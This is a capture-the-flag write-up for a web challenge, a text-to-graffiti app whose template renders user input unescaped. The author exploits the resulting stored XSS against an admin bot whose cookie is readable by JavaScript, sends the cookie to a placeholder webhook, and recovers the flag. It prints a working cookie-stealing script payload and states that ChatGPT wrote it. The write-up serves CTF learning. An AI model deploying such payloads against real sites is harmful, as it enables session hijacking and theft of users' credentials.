# plain texts are boring | baby

*Welcome to The Font Lab! We've just released a cool new tool to turn your boring text into aesthetic graffiti-like art.*

*Disclaimer: This web app is currently in its Beta phase, and the rendering engine sometimes acts up if you give it unusual inputs. If you find a bug or spot anything weird, please report the URL using our Report to Admin feature. Our Admin is on standby and will review your submitted link immediately!*

**Attachment:** `dist.zip` & http://103.185.52.198:47126/
**Author:** eve

**Solution:**

![](../assets/regen_78ec206e2f.png)

When I opened the site, a program converts text into graffiti. Then I checked the website's source code and found an XSS in `view.html`:

```html
{{ teks | safe }}
```

`teks` comes straight from user input, but it is rendered with the `| safe` filter. So if I put a script in, the browser treats it as real HTML/JavaScript. That is a stored XSS.

I asked ChatGPT to write the payload:

```html
<script>fetch('https://WEBHOOK/?c='+encodeURIComponent(document.cookie))</script>
```

The flag is in `bot.js`:

```js
await page.setCookie({
    name: 'kuki',
    value: 'PETIR{fakeflag}',
    domain: 'web',
    httpOnly: false,
    secure: false
});
```

The bot sets the cookie `kuki`, and it sets `httpOnly: false`. That means JavaScript can read the cookie through `document.cookie`. So when the admin opens my XSS page, the payload just has to send the cookie to my webhook.

The `/report` endpoint says the admin will review weird or broken spray. So I gave it the URL with the script parameter I already prepared:

![](../assets/regen_d4895a7711.png)

After reporting, I checked the response that arrived at the webhook and got the flag:

![](../assets/regen_f38b404cfc.png)

**Flag:** `PETIR{tanknight_stop_forcing_me_to_make_challs}`
